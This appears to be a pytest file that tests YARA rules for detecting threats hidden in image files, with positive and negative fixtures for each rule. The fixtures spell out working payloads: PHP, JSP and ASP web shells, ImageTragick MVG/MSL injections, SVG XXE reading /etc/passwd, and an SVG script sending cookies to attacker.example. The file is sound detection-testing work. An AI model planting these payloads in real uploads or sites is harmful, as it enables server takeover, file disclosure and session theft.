"""The bundled YARA rules: every rule has a positive fixture and negatives.

All fixtures are built in code. Payloads are inert strings that only match
the patterns; nothing here is executable.
"""

from __future__ import annotations

import io
import re
import struct
import zipfile

import pytest

from conftest import build_jpeg, build_png
from litmus.artifact import load_bytes
from litmus.signatures import BUNDLED_RULES, RULESET_VERSION, build_signature_inspectors

yara = pytest.importorskip("yara")

RULES_FILE = BUNDLED_RULES / "image_threats.yar"

# --- fixture builders ---------------------------------------------------------


def gif() -> bytes:
    return b"GIF89a\x01\x00\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x01\x00;"


def webp() -> bytes:
    body = b"WEBPVP8 " + struct.pack("<I", 10) + b"\x00" * 10
    return b"RIFF" + struct.pack("<I", len(body)) + body


def bmp() -> bytes:
    return b"BM" + struct.pack("<IHHI", 58, 0, 0, 54) + b"\x00" * 44


def tiff_le() -> bytes:
    return b"II*\x00" + struct.pack("<I", 8) + b"\x00" * 8


def tiff_be() -> bytes:
    return b"MM\x00*" + struct.pack(">I", 8) + b"\x00" * 8


def ico() -> bytes:
    return b"\x00\x00\x01\x00\x01\x00" + b"\x00" * 16


def isobmff(brand: bytes) -> bytes:
    return struct.pack(">I", 24) + b"ftyp" + brand + b"\x00\x00\x00\x00" + b"mif1" + b"\x00" * 4


IMAGES = {
    "png": build_png,
    "jpeg": build_jpeg,
    "gif": gif,
    "webp": webp,
    "bmp": bmp,
    "tiff_le": tiff_le,
    "tiff_be": tiff_be,
    "ico": ico,
    "heic": lambda: isobmff(b"heic"),
    "avif": lambda: isobmff(b"avif"),
}

PHP_SHELL = b"<?php system($_GET['c']); ?>"
PHP_SHORT = b"<?= `id`; $x = $_POST['x']; ?>"
JSP_SHELL = (
    b'<%@ page import="java.io.*" %><% Runtime.getRuntime().exec(request.getParameter("c")); %>'
)
ASP_SHELL = b'<%eval request("c")%>'
HTML_SCRIPT = b"<script>alert(1)</script>"
HTML_ONERROR = b"<img src=x onerror=alert(1)>"

MVG_URL_PIPE = (
    b"push graphic-context\n"
    b"viewbox 0 0 640 480\n"
    b"fill 'url(https://example.com/image.jpg\"|ls \"-la)'\n"
    b"pop graphic-context\n"
)
MVG_EPHEMERAL = (
    b"push graphic-context\nviewbox 0 0 640 480\n"
    b"image over 0,0 0,0 'ephemeral:/tmp/delete.txt'\npop graphic-context\n"
)
MVG_LABEL = b"viewbox 0 0 10 10\nimage over 0,0 0,0 'label:@/etc/passwd'\n"
MSL_MOVE = (
    b'<?xml version="1.0" encoding="UTF-8"?>\n<image>\n'
    b'<read filename="/tmp/image.gif" />\n<write filename="/var/www/shell.php" />\n</image>\n'
)
MVG_BENIGN = b"push graphic-context\nviewbox 0 0 10 10\nfill 'url(#grad)'\npop graphic-context\n"

SVG_XXE = (
    b'<?xml version="1.0"?>\n<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
    b'<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>\n'
)
SVG_XXE_HTTP = (
    b'<!DOCTYPE svg [ <!ENTITY % remote PUBLIC "x" "http://attacker.example/x.dtd"> ]>\n'
    b'<svg xmlns="http://www.w3.org/2000/svg"/>\n'
)
SVG_INTERNAL_ENTITY = (
    b'<?xml version="1.0"?>\n<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" '
    b'"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [\n'
    b'  <!ENTITY ns_svg "http://www.w3.org/2000/svg">\n]>\n'
    b'<svg xmlns="&ns_svg;" width="1" height="1"/>\n'
)
XML_XXE_NOT_SVG = (
    b'<?xml version="1.0"?>\n<!DOCTYPE foo [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>\n'
    b"<foo>&x;</foo>\n"
)
SVG_EXFIL = (
    b'<svg xmlns="http://www.w3.org/2000/svg">'
    b'<script>fetch("https://attacker.example/?c=" + document.cookie)</script></svg>'
)
SVG_REDIRECT = (
    b'<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg">\n'
    b'<script type="text/javascript">window.location = "https://attacker.example/";</script>\n'
    b"</svg>\n"
)
SVG_CLEAN = (
    b'<?xml version="1.0"?>\n<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1 1">'
    b'<rect width="1" height="1" fill="red"/></svg>\n'
)
SVG_BENIGN_SCRIPT = (
    b'<svg xmlns="http://www.w3.org/2000/svg"><script>console.log("hi")</script></svg>'
)
HTML_INLINE_SVG = (
    b"<!DOCTYPE html>\n<html><body><svg viewBox='0 0 1 1'></svg>"
    b"<script>fetch('/api').then(r => r.json())</script></body></html>\n"
)
VUE_INLINE_SVG = (
    b"<template><svg viewBox='0 0 1 1'></svg></template>\n"
    b"<script>fetch('/api'); eval('1')</script>\n"
)


def jar(*names: str) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name in names:
            zf.writestr(name, b"Manifest-Version: 1.0\n" if name.endswith(".MF") else b"x")
    return buf.getvalue()


def pe(*, valid_signature: bool = True) -> bytes:
    header = bytearray(0x100)
    header[0:8] = b"MZ\x90\x00\x03\x00\x00\x00"
    header[0x3C:0x40] = struct.pack("<I", 0x80)
    if valid_signature:
        header[0x80:0x86] = b"PE\x00\x00\x64\x86"
    return bytes(header)


def elf() -> bytes:
    return b"\x7fELF\x02\x01\x01" + b"\x00" * 57


def as_text(payload: bytes) -> bytes:
    """The marker as prose in a plain text file (no image or markup start)."""
    return b"Notes on a payload seen in the wild:\n" + payload + b"\nEnd of notes.\n"


# --- matching helper ----------------------------------------------------------


@pytest.fixture(scope="module")
def match():
    (inspector,) = build_signature_inspectors(["yara"])

    def run(data: bytes, name: str = "sample.bin") -> set[str]:
        from pathlib import Path

        outcome = inspector.inspect(load_bytes(data, path=Path(name)))
        assert outcome.ran, outcome.reason
        return {str(f.details["rule"]) for f in outcome.findings}

    return run


# --- rule inventory -----------------------------------------------------------

POSITIVES: dict[str, list[tuple[str, bytes]]] = {
    "litmus_php_in_image": [
        ("png", build_png() + PHP_SHELL),
        ("jpeg short tag", build_jpeg() + PHP_SHORT),
    ],
    "litmus_jsp_asp_in_image": [
        ("gif jsp", gif() + JSP_SHELL),
        ("jpeg asp", build_jpeg() + ASP_SHELL),
    ],
    "litmus_imagetragick_mvg_msl": [
        ("mvg url pipe", MVG_URL_PIPE),
        ("mvg ephemeral", MVG_EPHEMERAL),
        ("mvg label", MVG_LABEL),
        ("msl move", MSL_MOVE),
        ("msl appended to png", build_png() + b"\n" + MSL_MOVE),
    ],
    "litmus_gifar_jar_polyglot": [
        ("gif + manifest", gif() + jar("META-INF/MANIFEST.MF", "a/B.class")),
        ("gif + class only", gif() + jar("a/B.class")),
    ],
    "litmus_html_script_polyglot": [
        ("png script", build_png() + HTML_SCRIPT),
        ("jpeg onerror", build_jpeg() + HTML_ONERROR),
    ],
    "litmus_svg_xxe": [("file", SVG_XXE), ("http", SVG_XXE_HTTP)],
    "litmus_svg_script_exfil": [("cookie", SVG_EXFIL), ("redirect", SVG_REDIRECT)],
    "litmus_pe_elf_in_image": [
        ("png + pe", build_png() + pe()),
        ("jpeg + elf", build_jpeg() + elf()),
    ],
}

NEGATIVES: dict[str, list[tuple[str, bytes]]] = {
    "litmus_php_in_image": [
        ("clean png", build_png()),
        ("clean jpeg", build_jpeg()),
        ("marker in text", as_text(PHP_SHELL)),
        ("harmless php in png", build_png() + b"<?php echo 1; ?>"),
    ],
    "litmus_jsp_asp_in_image": [
        ("clean gif", gif()),
        ("clean jpeg", build_jpeg()),
        ("marker in text", as_text(JSP_SHELL + ASP_SHELL)),
    ],
    "litmus_imagetragick_mvg_msl": [
        ("clean png", build_png()),
        ("benign mvg", MVG_BENIGN),
        ("marker in text", as_text(b"x" * 300 + MVG_URL_PIPE)),
    ],
    "litmus_gifar_jar_polyglot": [
        ("clean gif", gif()),
        ("gif + plain zip", gif() + jar("readme.txt")),
        ("jar without image", jar("META-INF/MANIFEST.MF", "a/B.class")),
    ],
    "litmus_html_script_polyglot": [
        ("clean png", build_png()),
        ("clean jpeg", build_jpeg()),
        ("marker in text", as_text(HTML_SCRIPT + HTML_ONERROR)),
    ],
    "litmus_svg_xxe": [
        ("clean svg", SVG_CLEAN),
        ("internal entity (Illustrator style)", SVG_INTERNAL_ENTITY),
        ("xxe in non-svg xml", XML_XXE_NOT_SVG),
        ("marker in text", as_text(SVG_XXE)),
    ],
    "litmus_svg_script_exfil": [
        ("clean svg", SVG_CLEAN),
        ("benign script", SVG_BENIGN_SCRIPT),
        ("html page with inline svg", HTML_INLINE_SVG),
        ("vue component with inline svg", VUE_INLINE_SVG),
        ("marker in text", as_text(SVG_EXFIL)),
    ],
    "litmus_pe_elf_in_image": [
        ("clean png", build_png()),
        ("clean jpeg", build_jpeg()),
        ("png + mz without pe", build_png() + pe(valid_signature=False)),
        ("bare pe", pe()),
        ("bare elf", elf()),
    ],
}


def _cases(table: dict[str, list[tuple[str, bytes]]]) -> list[object]:
    return [
        pytest.param(rule, data, id=f"{rule}-{label}")
        for rule, items in table.items()
        for label, data in items
    ]


def _public_rules() -> list[object]:
    return [r for r in yara.compile(filepath=str(RULES_FILE)) if not r.is_private]


def test_every_public_rule_has_positive_and_negative_fixtures() -> None:
    names = {r.identifier for r in _public_rules()}
    assert names == set(POSITIVES) == set(NEGATIVES)
    assert all(len(v) >= 2 for v in NEGATIVES.values())


def test_every_rule_has_required_meta() -> None:
    for rule in _public_rules():
        meta = rule.meta
        assert meta["author"] == "litmus", rule.identifier
        assert meta["severity"] in {"high", "medium", "low"}, rule.identifier
        assert meta["description"], rule.identifier
        assert str(meta["reference"]).startswith("https://"), rule.identifier


def test_ruleset_version_matches_rules_file() -> None:
    text = RULES_FILE.read_text(encoding="utf-8")
    assert re.search(r'ruleset_version = "([^"]+)"', text).group(1) == RULESET_VERSION  # type: ignore[union-attr]
    readme = (BUNDLED_RULES / "README.md").read_text(encoding="utf-8")
    assert f"Ruleset version: **{RULESET_VERSION}**" in readme


def test_rules_compile_without_warnings() -> None:
    yara.compile(filepath=str(RULES_FILE), error_on_warning=True)


@pytest.mark.parametrize(("rule", "data"), _cases(POSITIVES))
def test_rule_matches_positive(match, rule: str, data: bytes) -> None:
    assert rule in match(data)


@pytest.mark.parametrize(("rule", "data"), _cases(NEGATIVES))
def test_rule_skips_negative(match, rule: str, data: bytes) -> None:
    assert rule not in match(data)


@pytest.mark.parametrize("kind", sorted(IMAGES))
def test_image_magic_covers_every_listed_format(match, kind: str) -> None:
    assert "litmus_php_in_image" in match(IMAGES[kind]() + PHP_SHELL)
    assert match(IMAGES[kind]()) == set()


def test_video_container_is_not_treated_as_image(match) -> None:
    assert match(isobmff(b"mp42") + PHP_SHELL) == set()


def test_clean_fixtures_match_nothing(match) -> None:
    for data in (build_png(), build_jpeg(), gif(), SVG_CLEAN, MVG_BENIGN, SVG_INTERNAL_ENTITY):
        assert match(data) == set()


def test_rules_file_does_not_match_itself(match) -> None:
    assert match(RULES_FILE.read_bytes(), "image_threats.yar") == set()
